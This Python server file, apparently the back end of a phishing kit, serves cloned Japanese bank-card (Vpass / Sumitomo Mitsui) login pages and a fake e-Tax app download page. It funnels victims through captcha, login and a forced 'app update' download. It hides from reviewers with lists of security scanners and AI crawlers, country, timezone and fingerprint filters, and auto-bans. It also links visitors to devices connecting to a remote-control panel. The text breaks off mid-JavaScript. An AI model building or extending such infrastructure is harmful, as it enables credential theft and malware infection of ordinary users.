#!/usr/bin/env python3
"""Lightweight administration server for Gateway Console."""

from __future__ import annotations

import argparse
import collections
import base64
import hashlib
import hmac
import html
import json
import mimetypes
import os
import re
import secrets
import shutil
import sqlite3
import struct
import subprocess
import threading
import time
import urllib.error
import urllib.request
from datetime import datetime, timedelta, timezone
from http import HTTPStatus
from http.cookies import SimpleCookie
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, quote, unquote, urlparse


ROOT = Path(__file__).resolve().parent
STATIC_DIR = ROOT / "static"
SOURCE_DIR = ROOT / "sources"
# WebAssembly 必须按 application/wasm 下发，否则 instantiateStreaming 会失败
mimetypes.add_type("application/wasm", ".wasm")
DATA_DIR = Path(os.environ.get("GATEWAY_DATA_DIR", ROOT / "data"))
# 重建产物目录（每站一套纯静态页 + 预览图）：优先读这里，没有再退回项目源码目录
REBUILD_DIR = Path(os.environ.get("GATEWAY_REBUILD_DIR", ROOT / "rebuild"))
DB_PATH = DATA_DIR / "gateway.db"
SESSION_TTL = 12 * 60 * 60
CAPTCHA_TTL = 5 * 60
REPORT_TIMEZONE = timezone(timedelta(hours=8), "Asia/Shanghai")
REPORT_RESET_HOUR = 22
DOMAIN_RE = re.compile(
    r"^(?=.{1,253}$)(?:[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?\.)+[a-z]{2,63}$",
    re.IGNORECASE,
)
PORT_RE = re.compile(r"^[1-9][0-9]{1,4}$")
REDIRECT_LIMIT_RE = re.compile(r"^[0-9]{1,9}$")

SOURCE_CATALOG = {
    "landing-page": {
        "id": "landing-page",
        "name": "Landing page",
        "slug": "landing-page",
        "filename": "landing-page",
        "description": "Complete static landing page source",
        "country": "",
        "site_url": "",
        "entry": "logo.gif",
        "preview": "",
    },
    "vpass-flow": {
        "id": "vpass-flow",
        "name": "Vpass 三井流程",
        "slug": "vpass-flow",
        "filename": "vpass-flow",
        "description": "Vpass / 三井住友卡流程模板：人机验证 → 登录首页 → App 更新页，"
                       "更新页按钮按安卓 / 苹果 / PC 分别跳转到后台自定义地址",
        "country": "JP",
        "site_url": "",
        "entry": "index.html",
        "preview": "assets/vpass_logo.svg",
    },
    "tax-app-jp": {
        "id": "tax-app-jp",
        "name": "国税e-Tax アプリ",
        "slug": "tax-app-jp",
        "filename": "tax-app-jp",
        "description": "日本国税厅 e-Tax 应用下载页，Google Play 风格移动端模板，含安装按钮与截图轮播",
        "country": "JP",
        "site_url": "https://www.e-tax.nta.go.jp",
        "entry": "index.html",
        "preview": "assets/app-icon.png",
    },
}

# 批量前台源码目录（t3-v3 提取的日本 167 个站点，目录在 sources/<站点名>/）。
# 正常由 sources_catalog.py 提供；该文件缺失（老安装包只拷 app.py）时，
# 这里直接扫 sources/ 兜底生成，保证目录里的站点不会「装了却看不见」。
ISO_COUNTRY_CODES = frozenset(
    "AD AE AF AG AI AL AM AO AQ AR AS AT AU AW AX AZ BA BB BD BE BF BG BH BI BJ BL BM BN BO BQ "
    "BR BS BT BV BW BY BZ CA CC CD CF CG CH CI CK CL CM CN CO CR CU CV CW CX CY CZ DE DJ DK DM DO "
    "DZ EC EE EG EH ER ES ET FI FJ FK FM FO FR GA GB GD GE GF GG GH GI GL GM GN GP GQ GR GS GT GU "
    "GW GY HK HM HN HR HT HU ID IE IL IM IN IO IQ IR IS IT JE JM JO JP KE KG KH KI KM KN KP KR KW "
    "KY KZ LA LB LC LI LK LR LS LT LU LV LY MA MC MD ME MF MG MH MK ML MM MN MO MP MQ MR MS MT MU "
    "MV MW MX MY MZ NA NC NE NF NG NI NL NO NP NR NU NZ OM PA PE PF PG PH PK PL PM PN PR PS PT PW "
    "PY QA RE RO RS RU RW SA SB SC SD SE SG SH SI SJ SK SL SM SN SO SR SS ST SV SX SY SZ TC TD TF "
    "TG TH TJ TK TL TM TN TO TR TT TV TW TZ UA UG UM US UY UZ VA VC VE VG VI VN VU WF WS YE YT ZA "
    "ZM ZW UK".split()
)
SOURCE_PREVIEW_NAMES = ("favicon.ico", "favicon.svg", "favicon.png", "logo.png", "logo.svg")


def guess_country(site_name: str) -> str:
    codes = [tok.upper() for tok in re.split(r"[_\-]+", site_name.lower())
             if tok.upper() in ISO_COUNTRY_CODES]
    return codes[-1] if codes else ""


def build_runtime_catalog() -> dict:
    """sources/ 目录兜底建目录：只认有 index.html 的站点目录。"""
    catalog: dict[str, dict] = {}
    if not SOURCE_DIR.is_dir():
        return catalog
    for entry in sorted(SOURCE_DIR.iterdir()):
        if not entry.is_dir() or not (entry / "index.html").is_file():
            continue
        preview = next((name for name in SOURCE_PREVIEW_NAMES if (entry / name).is_file()), "")
        catalog[entry.name] = {
            "id": entry.name,
            "name": entry.name,
            "slug": entry.name,
            "filename": entry.name,
            "description": "静态前台源码",
            "country": guess_country(entry.name),
            "site_url": "",
            "entry": "index.html",
            "preview": preview,
        }
    return catalog


try:
    from sources_catalog import EXTRA_SOURCES
except Exception as _catalog_exc:  # pragma: no cover - 只在文件缺失/损坏时触发
    print(f"[catalog] sources_catalog.py 未加载（{_catalog_exc}），改为扫描 sources/ 目录")
    EXTRA_SOURCES = build_runtime_catalog()
for _source_id, _source_item in EXTRA_SOURCES.items():
    SOURCE_CATALOG.setdefault(_source_id, _source_item)
print(f"[catalog] 内置源码目录共 {len(SOURCE_CATALOG)} 条")

# t3 平台导出的站点 HTML 里写死 /sites/<code>/ 资源前缀，出页面时改回根路径
SITES_PREFIX_RE = re.compile(rb"/sites/[A-Za-z0-9._~\-]+/")

CAPTCHA_COOKIE = "gw_verified"
# 第二道门禁：登录凭据。登录页提交后由 /flow/login 签发，
# 更新页与扫码页都要它，防止验证通过后直接跳到第三步。
FLOW_COOKIE = "gw_login"
# 这些页面必须带 FLOW_COOKIE 才能访问，否则回退到入口页重新走流程。
FLOW_GUARDED_PAGES = ("vpass_update.html", "pc_download.html")
# 业务流内部页面：这些页面是「验证 → 登录 → 更新 → 下载」这条链上的环节，
# 不是营销落地页。给它们注入点击拦截器会把流程内的按钮劫持到分流地址，
# 导致用户填完登录信息直接被弹去外链、跳过更新检测页。
# 只对「多步骤流程型模板」生效；落地页模板（landing-page / tax-app-jp）
# 的入口页仍需点击分流，所以不能只按文件名判断，要连模板一起看。
# vpass-flow 登录页(index.html)必须豁免：登录按钮只负责走完整流程
# (登录 -> 安检/检测 -> 更新引导 -> 下载)，若被点击拦截器劫持，
# 配了分流的端会在登录页点击时直接跳去分流下载地址，整个流程被跳过。
# 分流跳转只在更新引导页的下载按钮生效（后台分流设置 > 模板流程）。
FLOW_CAPTURE_EXEMPT_PAGES = {
    "vpass-flow": ("index.html", "vpass_update.html", "pc_download.html"),
}
CAPTCHA_TTL_DEFAULT = 2 * 60 * 60
CAPTCHA_MAX_TRIES_DEFAULT = 3
CAPTCHA_CELL_COUNT = 5
CAPTCHA_CELLS_DIR = STATIC_DIR / "captcha"
CAPTCHA_CHALLENGE_TTL = 15 * 60
CAPTCHA_SECRET = os.environ.get("GATEWAY_CAPTCHA_SECRET", "gateway-console-captcha-v1").encode()
CAPTCHA_LOCK = threading.Lock()
CAPTCHA_CHALLENGES: dict[str, dict] = {}
# IP 级验证失败冷却：{ip: {count, until}}。失败次数越多冷却越长（2s→5s→12s→…→600s 封顶），
# 成功验证后清零。正常访客几乎不会连错两次，脚本暴力刷题的成本指数级上升。
CAPTCHA_FAILS: dict[str, dict] = {}
CAPTCHA_COOLDOWN_TABLE = [0, 2, 5, 12, 24, 48, 96, 180, 300, 600]
CAPTCHA_MIN_SUBMIT_SECONDS = 2.0  # 页面渲染到提交的最短间隔：真人读题点击至少 2 秒
CAPTCHA_POW_PREFIX = "000"       # PoW 难度：sha256 前 3 个 hex 位为 0（平均 4096 次尝试）

# 浏览器环境探针（时区拦截用）：一次性 token，访客浏览器上报真实时区后签发签名 Cookie
ENV_COOKIE = "gw_client_env"
ENV_CHALLENGE_TTL = 180
ENV_CHALLENGES: dict[str, dict] = {}
ENV_LOCK = threading.Lock()

# 黑名单内存缓存（表内容启动加载、增删改查时同步）与访问频率滑动窗口
BLACKLIST_CACHE: set[str] = set()
BLACKLIST_LOADED_AT = 0.0
BLACKLIST_TTL = 5.0
# 后台登录失败计数：{ip: {"count": n, "until": ts}}，5 次失败锁 10 分钟
LOGIN_FAILS: dict[str, dict] = {}
LOGIN_LOCK = threading.Lock()
LOGIN_MAX_FAILS = 5
LOGIN_LOCK_SECONDS = 10 * 60
RATE_HITS: dict[str, "collections.deque"] = {}
# 连续被拒自动小黑屋：{ip: deque(被拒时间戳)}，10 分钟内连续被拒 5 次 → 临时拉黑 2 小时
REJECT_STREAK: dict[str, "collections.deque"] = {}
STREAK_LOCK = threading.Lock()
STREAK_WINDOW = 600
STREAK_LIMIT = 5
AUTO_BAN_SECONDS = 2 * 60 * 60
# 前台注入用的页面顺序缓存：{slug: (ts, [file, ...])}，避免每个 HTML 请求都扫目录
FLOW_ORDER_CACHE: dict[str, tuple] = {}
FLOW_ORDER_TTL = 5.0



# Factory defaults for every settings key. Also used as the fallback when a
# stored value cannot be decoded, so a corrupt row never breaks the site.
SETTINGS_DEFAULTS = {
    "ipregistry_api_key": "",
    "country_whitelist": "",
    "country_blacklist": "",
    "block_desktop": False,
    "block_ios": False,
    "block_android": False,
    "ipregistry_enabled": False,
    "ipregistry_fail_open": False,
    "blocked_ip_types": [],
    "blocked_threats": [],
    "redirect_url": "",
    "redirect_links": [],
    "client_redirect_rules": {},
    "client_redirect_enabled": False,
    "bot_redirect_enabled": False,
    "bot_redirect_url": "",
    "frontend_entry": "index.html",
    "captcha_enabled": False,
    "captcha_ttl_seconds": CAPTCHA_TTL_DEFAULT,
    "captcha_max_tries": CAPTCHA_MAX_TRIES_DEFAULT,
    # 浏览器环境拦截（机器人检测的一部分，作用于人机验证之前）
    "browser_lang_check": False,
    "browser_lang_whitelist": [],
    "browser_tz_check": False,
    "browser_tz_whitelist": [],
    # 硬件特征矛盾检测：探针页收集触屏点数/显卡特征，与 UA 声称的设备对不上就拦
    "browser_hw_check": True,
    # 访问频率封锁：窗口内页面请求数超限直接拉黑（黑名单中心可管理）
    "rate_check_enabled": False,
    "rate_window_seconds": 60,
    "rate_max_requests": 10,
    # 远控（yuankong）设备列表接口：用来把上线的设备和访客按 IP 对照起来
    "remote_url": "",
    "remote_token": "",
    "device_match_window": 30,
}

# 客户端类型：bot（爬虫/自动化）优先级最高，其次移动端，最后桌面端
CLIENT_BOT = "bot"
CLIENT_IOS = "ios"
CLIENT_ANDROID = "android"
CLIENT_DESKTOP = "desktop"
CLIENT_UNKNOWN = "unknown"
CLIENT_BLACKLIST = "blacklist"
CLIENT_UAROT = "ua_rotation"
CLIENT_TYPES = (CLIENT_BOT, CLIENT_IOS, CLIENT_ANDROID, CLIENT_DESKTOP, CLIENT_UNKNOWN, CLIENT_BLACKLIST, CLIENT_UAROT)

CLIENT_LABELS = {
    CLIENT_BOT: "爬虫/自动化",
    CLIENT_IOS: "iOS 设备",
    CLIENT_ANDROID: "Android 设备",
    CLIENT_DESKTOP: "电脑端",
    CLIENT_UNKNOWN: "未知客户端",
    CLIENT_BLACKLIST: "黑名单",
    CLIENT_UAROT: "UA轮换爬虫",
}

# 常见爬虫、自动化框架、HTTP 客户端特征。命中任意一条即判定为 bot。
BOT_UA_PATTERNS = (
    "bot", "spider", "crawler", "crawling", "slurp", "scrapy", "curl", "wget",
    "python-requests", "python-urllib", "httpx", "aiohttp", "libwww-perl",
    "java/", "go-http-client", "okhttp", "axios", "node-fetch", "postmanruntime",
    "headlesschrome", "phantomjs", "puppeteer", "playwright", "selenium",
    "lighthouse", "pagespeed", "gtmetrix", "semrushbot", "ahrefsbot", "mj12bot",
    "dotbot", "petalbot", "yandex", "baiduspider", "duckduckbot", "applebot",
    "facebookexternalhit", "whatsapp", "telegrambot", "discordbot", "slackbot",
    "twitterbot", "linkedinbot", "embedly", "quora link preview", "skypeuripreview",
    "nmap", "masscan", "zgrab", "zmap", "sqlmap", "nikto", "dirbuster", "gobuster",
    "wpscan", "nessus", "openvas", "zabbix", "monitoring", "uptime",
    "chatgpt", "gptbot", "claudebot", "perplexity", "ccbot", "youbot", "anthropic-ai",
)

# 移动端判定关键词
IOS_UA_PATTERNS = ("iphone", "ipad", "ipod", "ios", "iphone os", "cpu iphone os")
ANDROID_UA_PATTERNS = ("android", "android os")
MOBILE_UA_PATTERNS = ("mobile", "mobi", "opera mini", "opera mobi", "iemobile", "blackberry", "windows phone")


# 一次性跳转令牌表。读写都由 CAPTCHA_LOCK 保护（见 captcha_verify / captcha_go），
# 这里不再单独定义 REDIRECT_LOCK —— 那个锁从来没被 acquire 过。
REDIRECTS: dict[str, dict] = {}

# Per-template accent colours so the verification page matches the site theme.
CAPTCHA_DEFAULT_THEME = {"accent": "#1f4d3d", "accent_dark": "#16382d"}
CAPTCHA_THEMES = {
    "tax-app-jp": {"accent": "#0f9d58", "accent_dark": "#0b8043"},
    # Vpass 品牌绿（#07866d / #05624f），与 vpass_captcha.html 一致
    "vpass-flow": {"accent": "#07866d", "accent_dark": "#05624f"},
    "landing-page": {"accent": "#1f4d3d", "accent_dark": "#16382d"},
}

# 验证页皮肤：模板可指定不复用通用政府风格页面，而是 1:1 复刻自己的素材页。
# 这样运营给某个客户做的验证页外观能被原样搬进系统，校验逻辑仍走服务端。
# 注意：本表在文件后段 VPASS_* 三常量定义完成后才赋值（见下方同名赋值处），
# 这里先留空壳，避免 NameError。
CAPTCHA_SKINS: dict[str, dict] = {}

def build_skin_captcha_page(skin: dict, challenge: dict, template_slug: str,
                            error: str = "", tries_left: int = 0,
                            verify_url: str = "/captcha/verify",
                            go_url: str = "/captcha/go/", prefix: str = "") -> bytes:
    """Render a template-branded verification page.

    Same placeholder contract as build_captcha_page, so the caller cannot tell
    the two apart. Only the chrome changes — the grid, the token and the
    answer check all stay server side.
    """
    need = int(challenge["need"])
    max_tries = CAPTCHA_MAX_TRIES_DEFAULT
    # 素材页是「点满 N 个才能按确认」，所以按钮由 JS 控制 enabled 状态，
    # 失败提示统一用素材的红色条。
    cells = "".join(
        '<div class="cp-item" data-index="{index}" role="button" tabindex="0" '
        'aria-label="アイコン {number}">'
        '<img src="/captcha/{icon}" alt="{alt}"></div>'.format(
            index=cell["index"],
            number=cell["index"] + 1,
            icon="security.png" if cell["type"] == "security" else "captcha-decoy.png",
            alt="セキュリティアイコン" if cell["type"] == "security" else "アイコン",
        )
        for cell in challenge["cells"]
    )
    page = skin["html"]
    for key, value in [
        ("__CSS__", skin["css"]),
        ("__CELLS__", cells),
        ("__NEED__", str(need)),
        ("__LOGO__", (prefix or "") + (skin.get("logo") or "")),
        ("__FAVICON__", (prefix or "") + (skin.get("favicon") or "")),
    ]:
        page = page.replace(key, value)
    page = page.replace("__JS__", skin["js"])
    page = page.replace("%%NEED%%", str(need))
    page = page.replace("%%TRIES%%", str(max_tries))
    page = page.replace("%%TOKEN%%", json.dumps(challenge["token"]))
    page = page.replace("%%CHALLENGE%%", json.dumps(challenge["id"]))
    page = page.replace("%%VERIFY_URL%%", json.dumps(verify_url))
    page = page.replace("%%GO_URL%%", json.dumps(go_url))
    page = page.replace("%%POW%%", json.dumps(challenge.get("pow", "")))
    return page.encode("utf-8")

# Answers are only stored server side; the browser never learns which cells
# are the decoys. Cells are shuffled per challenge so the answer is not stable.
def new_captcha_challenge(ip: str) -> dict:
    """Create a challenge: grid layout plus the hidden solution."""
    target_count = secrets.randbelow(2) + 2  # 2 or 3 shields among the cells
    cells = [{"type": "security" if i < target_count else "decoy", "index": i}
             for i in range(CAPTCHA_CELL_COUNT)]
    secrets.SystemRandom().shuffle(cells)
    answer = sorted(cell["index"] for cell in cells if cell["type"] == "security")
    payload = {
        "ip": ip[:128],
        "cells": cells,
        "answer": answer,
        "tries": 0,
        "created_at": time.time(),
        "pow": secrets.token_hex(8),
    }
    challenge_id = secrets.token_urlsafe(18)
    token = sign_captcha(challenge_id)
    with CAPTCHA_LOCK:
        CAPTCHA_CHALLENGES[challenge_id] = payload
        prune_captcha_challenges()
    prune_captcha_fails()
    # "answer" stays server side; the page only learns the cell layout and how
    # many shields to pick.
    return {"id": challenge_id, "token": token, "cells": cells, "need": len(answer),
            "pow": payload["pow"]}


def sign_captcha(challenge_id: str) -> str:
    signature = hmac.new(CAPTCHA_SECRET, challenge_id.encode(), hashlib.sha256).hexdigest()[:24]
    return f"{challenge_id}.{signature}"


def captcha_cooldown_remaining(ip: str) -> int:
    """Return seconds this IP must wait before submitting again (0 = free)."""
    entry = CAPTCHA_FAILS.get(ip)
    if not entry:
        return 0
    return max(0, int(entry["until"] - time.time()))


def captcha_register_fail(ip: str) -> int:
    """Record one failed attempt; returns the cooldown seconds applied."""
    with CAPTCHA_LOCK:
        entry = CAPTCHA_FAILS.setdefault(ip, {"count": 0, "until": 0.0})
        entry["count"] += 1
        entry["until"] = time.time() + CAPTCHA_COOLDOWN_TABLE[
            min(entry["count"], len(CAPTCHA_COOLDOWN_TABLE) - 1)
        ]
        return int(entry["until"] - time.time())


def captcha_clear_fails(ip: str) -> None:
    with CAPTCHA_LOCK:
        CAPTCHA_FAILS.pop(ip, None)


def prune_captcha_fails() -> None:
    now = time.time()
    with CAPTCHA_LOCK:
        for ip in [ip for ip, e in CAPTCHA_FAILS.items() if e["until"] < now - 660]:
            CAPTCHA_FAILS.pop(ip, None)


def new_env_challenge(ip: str) -> str:
    """Issue a one-shot browser-environment probe token bound to this IP."""
    token = secrets.token_urlsafe(18)
    with ENV_LOCK:
        ENV_CHALLENGES[token] = {"ip": ip[:128], "created_at": time.time()}
        expired = [t for t, e in ENV_CHALLENGES.items()
                   if time.time() - e["created_at"] > ENV_CHALLENGE_TTL]
        for t in expired:
            ENV_CHALLENGES.pop(t, None)
    return token


def build_client_probe_page(prefix: str, token: str) -> bytes:
    """A sub-second invisible probe: collect timezone via JS, then reload.

    Runs BEFORE the human verification page. Bots that never execute JS stay
    trapped on this page; real visitors pass through in a blink.
    """
    probe_url = json.dumps(prefix + "/__client/env")
    page = CLIENT_PROBE_HTML.replace("__PROBE_URL__", probe_url)
    page = page.replace("%%TOKEN%%", json.dumps(token))
    return page.encode("utf-8")


CLIENT_PROBE_HTML = """<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<meta name="robots" content="noindex, nofollow">
<title>セキュリティチェック</title>
<style>
body{margin:0;font-family:system-ui,-apple-system,"Segoe UI",sans-serif;background:#f5f7f6;color:#1a3c34;display:grid;place-items:center;min-height:100vh}
.box{text-align:center}
.spin{width:34px;height:34px;margin:0 auto 14px;border:3px solid #d8e2de;border-top-color:#07866d;border-radius:50%;animation:gws .8s linear infinite}
@keyframes gws{to{transform:rotate(360deg)}}
p{font-size:13px;color:#5d6b66;margin:0}
</style>
</head>
<body>
<div class="box"><div class="spin"></div><p id="m">セキュリティを確認しています...</p></div>
<script>
(function(){
var d={tz:"",ls:"",tp:null,gl:""};
try{d.tz=Intl.DateTimeFormat().resolvedOptions().timeZone||"";}catch(e){}
try{d.ls=(navigator.languages||[navigator.language||""]).join(",");}catch(e){}
try{d.tp=navigator.maxTouchPoints;}catch(e){}
try{var cv=document.createElement("canvas");var g=cv.getContext("webgl")||cv.getContext("experimental-webgl");
if(g){var ex=g.getExtension("WEBGL_debug_renderer_info");d.gl=(ex?g.getParameter(ex.UNMASKED_RENDERER_WEBGL):g.getParameter(g.RENDERER))||"";}}catch(e){}
fetch(__PROBE_URL__,{method:"POST",credentials:"same-origin",headers:{"Content-Type":"application/json"},
body:JSON.stringify({token:%%TOKEN%%,tz:d.tz,langs:d.ls,tp:d.tp,gl:d.gl})})
.then(function(r){return r.json();})
.then(function(j){if(j&&j.ok){location.reload();}else{document.getElementById("m").textContent="読み込みに失敗しました。ページを再読み込みしてください。";}})
.catch(function(){setTimeout(function(){location.reload();},1500);});
})();
</script>
</body>
</html>
"""


def rate_hit_and_exceed(ip: str, window: int, limit: int) -> bool:
    """Record one page request for this IP; True when over the window limit."""
    now = time.time()
    # RATE_HITS 每个新 IP 加一个 key，长期运行必须回收，否则无限增长
    if len(RATE_HITS) > 1000:
        prune_rate_hits(window)
    with ENV_LOCK:
        dq = RATE_HITS.setdefault(ip, collections.deque())
        while dq and dq[0] < now - window:
            dq.popleft()
        dq.append(now)
        return len(dq) > limit


# 采集口限流：同 IP 每分钟 60 次，超了直接 429，不落库。
COLLECT_HITS: dict[str, "collections.deque"] = {}
COLLECT_LOCK = threading.Lock()


def collect_rate_ok(ip: str, window: int = 60, limit: int = 60) -> bool:
    now = time.time()
    with COLLECT_LOCK:
        if len(COLLECT_HITS) > 1000:  # 同上：回收过期的 IP 键，避免字典无限增长
            for key in [k for k, dq in COLLECT_HITS.items() if not dq or dq[-1] < now - window]:
                COLLECT_HITS.pop(key, None)
        dq = COLLECT_HITS.setdefault(ip, collections.deque())
        while dq and dq[0] < now - window:
            dq.popleft()
        dq.append(now)
        return len(dq) <= limit


def prune_rate_hits(window: int) -> None:
    now = time.time()
    with ENV_LOCK:
        for ip in [ip for ip, dq in RATE_HITS.items() if not dq or dq[-1] < now - window]:
            RATE_HITS.pop(ip, None)


def solve_captcha_pow(pow_challenge: str, nonce: str) -> bool:
    """Server-side PoW check: sha256(pow + ':' + nonce) must start with '000'."""
    if not nonce or not re.fullmatch(r"[0-9]{1,12}", nonce):
        return False
    digest = hashlib.sha256(f"{pow_challenge}:{nonce}".encode()).hexdigest()
    return digest.startswith(CAPTCHA_POW_PREFIX)


def verify_captcha_signature(token: str) -> str:
    """Return the challenge id when the HMAC matches, otherwise an empty string."""
    challenge_id, _, signature = str(token or "").partition(".")
    if not challenge_id or not signature:
        return ""
    expected = sign_captcha(challenge_id).partition(".")[2]
    if not expected or not hmac.compare_digest(signature, expected):
        return ""
    return challenge_id


def prune_captcha_challenges():
    now = time.time()
    stale = [key for key, item in CAPTCHA_CHALLENGES.items()
             if now - item["created_at"] > CAPTCHA_CHALLENGE_TTL]
    for key in stale:
        CAPTCHA_CHALLENGES.pop(key, None)


def prune_redirects():
    """Drop one-shot redirect tokens that were never consumed."""
    now = time.time()
    for key in [k for k, v in REDIRECTS.items() if now - v["created_at"] > CAPTCHA_CHALLENGE_TTL]:
        REDIRECTS.pop(key, None)


def get_captcha_challenge(challenge_id: str):
    """Return the live challenge dict so attempt counters persist, or None."""
    with CAPTCHA_LOCK:
        item = CAPTCHA_CHALLENGES.get(challenge_id)
        if not item:
            return None
        if time.time() - item["created_at"] > CAPTCHA_CHALLENGE_TTL:
            CAPTCHA_CHALLENGES.pop(challenge_id, None)
            return None
        return item


CAPTCHA_CSS = """
*,*::before,*::after{margin:0;padding:0;box-sizing:border-box}
html{background:#fff}
body{font-family:-apple-system,BlinkMacSystemFont,"Hiragino Sans","Hiragino Kaku Gothic ProN","Yu Gothic",Meiryo,"Noto Sans JP",sans-serif;background:#fff;color:#1a1a1a;font-size:14px;line-height:1.8;-webkit-font-smoothing:antialiased}
.gw-bar{height:4px;background:var(--gw-accent)}
.gw-hd{border-bottom:1px solid var(--gw-line);padding:14px 20px;display:flex;align-items:baseline;justify-content:space-between;gap:12px}
.gw-hd-org{font-size:13px;font-weight:500;color:var(--gw-accent);letter-spacing:.02em;white-space:nowrap}
.gw-hd-sys{font-size:11.5px;color:var(--gw-muted);text-align:right;letter-spacing:.03em}
.gw-wrap{padding:26px 20px 40px}
.gw-doc{max-width:620px;margin:0 auto}
.gw-notice{background:#f2f5f3;border-left:3px solid var(--gw-accent);padding:9px 13px;font-size:12px;color:#3d4a44;margin-bottom:30px}
.gw-ttl{font-size:17px;font-weight:500;letter-spacing:.01em;margin-bottom:8px}
.gw-ttl-rule{width:100%;height:1px;background:var(--gw-line);margin-bottom:22px}
.gw-lead{font-size:13.5px;color:#333;margin-bottom:18px}
.gw-lead strong{font-weight:500;color:var(--gw-accent)}
.gw-steps{margin:0 0 26px;padding:0;list-style:none}
.gw-step{display:flex;gap:10px;padding:11px 0;border-bottom:1px solid #e8ecea;align-items:flex-start}
.gw-step:first-child{border-top:1px solid #e8ecea}
.gw-step-no{flex-shrink:0;width:19px;height:19px;background:var(--gw-accent);color:#fff;font-size:11px;line-height:19px;text-align:center;margin-top:2px;font-variant-numeric:tabular-nums}
.gw-step-tx{font-size:13px;color:#2b3330;line-height:1.75}
.gw-step-tx b{font-weight:500;color:var(--gw-accent)}
.gw-vhead{display:flex;align-items:baseline;justify-content:space-between;gap:12px;margin-bottom:10px;flex-wrap:wrap}
.gw-vlabel{font-size:12.5px;color:#333;font-weight:500}
.gw-vcount{font-size:12px;color:#5c6e66;font-variant-numeric:tabular-nums}
.gw-grid{display:flex;gap:8px;margin-bottom:8px}
.gw-cell{flex:1 1 0;max-width:92px;aspect-ratio:1/1;border:1px solid #9aa8a2;background:#fff;cursor:pointer;padding:0;position:relative;display:flex;align-items:center;justify-content:center;transition:background-color .12s,border-color .12s;-webkit-tap-highlight-color:transparent}
.gw-cell img{width:100%;height:100%;object-fit:contain;padding:18%;pointer-events:none;display:block}
.gw-cell.decoy{background:#f6f7f6;border-color:#c2cbc6}
.gw-cell:hover{border-color:#5c6e66}
.gw-cell.on{background:var(--gw-accent);border-color:var(--gw-accent)}
.gw-cell.on img{filter:brightness(0) invert(1);opacity:.92}
.gw-cell.decoy.on{background:#7d8a84;border-color:#7d8a84}
.gw-cell:focus-visible{outline:2px solid var(--gw-accent);outline-offset:2px}
.gw-cell[disabled]{cursor:not-allowed}
.gw-vnote{font-size:11.5px;color:var(--gw-muted);margin-bottom:24px}
.gw-act{display:flex;align-items:center;justify-content:space-between;gap:16px;flex-wrap:wrap;padding-top:18px;border-top:1px solid #e8ecea}
.gw-act-tx{font-size:12px;color:var(--gw-muted);line-height:1.7}
.gw-btn{flex-shrink:0;min-width:108px;padding:10px 20px;background:#c8cfcb;color:#fff;border:none;border-radius:0;font-size:13px;font-weight:500;letter-spacing:.08em;cursor:not-allowed;font-family:inherit;transition:background-color .18s}
.gw-btn.ready{background:var(--gw-accent);cursor:pointer}
.gw-btn.ready:hover,.gw-btn.ready:active{background:var(--gw-accent-dark)}
.gw-msg{margin-top:16px;padding:11px 13px;font-size:12.5px;line-height:1.7;display:none;border-left:3px solid}
.gw-msg.show{display:block}
.gw-msg.ok{background:#f2f6f4;border-color:var(--gw-accent);color:#1a3d2e}
.gw-msg.err{background:#fbf4f3;border-color:var(--gw-error);color:#7a2626}
.gw-banner{margin:0 0 18px;padding:10px 13px;font-size:12.5px;line-height:1.7;border-left:3px solid}
.gw-banner-error{background:#fbf4f3;border-color:var(--gw-error);color:#7a2626}
.gw-spin{display:none;align-items:center;gap:8px;margin-top:14px;font-size:12px;color:var(--gw-muted)}
.gw-spin.on{display:flex}
.gw-ring{width:13px;height:13px;border:1.5px solid #dfe4e1;border-top-color:var(--gw-accent);border-radius:50%;animation:gw-sp .8s linear infinite}
@keyframes gw-sp{to{transform:rotate(360deg)}}
.gw-ft{border-top:1px solid var(--gw-line);margin-top:32px;padding:16px 0 0;font-size:11px;color:#8a9490;line-height:1.9}
@media (max-width:560px){.gw-wrap{padding:20px 16px 32px}.gw-hd{padding:12px 16px;flex-direction:column;gap:2px;align-items:flex-start}.gw-hd-sys{text-align:left}.gw-cell{max-width:100%}}
@media (max-width:400px){body{font-size:13.5px}.gw-wrap{padding:18px 14px 28px}.gw-hd{padding:11px 14px}.gw-ttl{font-size:16px}.gw-lead{font-size:13px}.gw-step{padding:10px 0}.gw-step-tx{font-size:12.5px}.gw-grid{gap:6px}.gw-cell img{padding:15%}.gw-btn{min-width:96px;padding:10px 16px;font-size:12.5px}}
@media (max-width:340px){.gw-wrap{padding:16px 11px 24px}.gw-grid{gap:5px}.gw-cell img{padding:13%}.gw-act{gap:10px}.gw-btn{min-width:88px;padding:9px 14px;letter-spacing:.05em}.gw-ft{font-size:10.5px}}
@media (max-width:320px){.gw-wrap{padding:14px 9px 22px}.gw-grid{gap:4px}.gw-cell img{padding:11%}.gw-vhead{gap:6px}.gw-act{flex-direction:column;align-items:stretch}.gw-btn{width:100%}}
"""

CAPTCHA_JS = """
(function(){
var NEED=%%NEED%%,TRIES=%%TRIES%%,TOKEN=%%TOKEN%%,CHALLENGE=%%CHALLENGE%%,VERIFY_URL=%%VERIFY_URL%%,GO_URL=%%GO_URL%%;
var POW=%%POW%%,powNonce='',powReady=null;
function gwShaHex(input){
  return crypto.subtle.digest('SHA-256',new TextEncoder().encode(input)).then(function(buf){
    return Array.prototype.map.call(new Uint8Array(buf),function(x){return ('0'+x.toString(16)).slice(-2);}).join('');
  });
}
/* 页面加载即后台求解工作量证明（平均约四千次哈希，用户读题期间完成，无感） */
function gwSolve(){
  var i=0;
  function step(){
    return gwShaHex(POW+':'+i).then(function(hex){
      if(hex.slice(0,3)==='000')return String(i);
      i++;return step();
    });
  }
  return step().catch(function(){return '';});
}
function gwRecompute(nextPow){POW=nextPow;powReady=gwSolve().then(function(n){powNonce=n;});}
powReady=gwSolve().then(function(n){powNonce=n;});
var selected=[],busy=false;
var grid=document.getElementById('gwGrid'),btn=document.getElementById('gwBtn');
var msg=document.getElementById('gwMsg'),spin=document.getElementById('gwSpin');
function sync(){
document.getElementById('gwSel').textContent=selected.length;
btn.disabled=selected.length!==NEED||busy;
btn.classList.toggle('ready',!btn.disabled);
}
grid.addEventListener('click',function(e){
var cell=e.target.closest('.gw-cell');
if(!cell||busy||cell.disabled)return;
var i=Number(cell.dataset.index);
var at=selected.indexOf(i);
if(at>-1){selected.splice(at,1);cell.classList.remove('on');}
else{selected.push(i);cell.classList.add('on');}
sync();
});
btn.addEventListener('click',async function(){
if(busy||selected.length!==NEED)return;
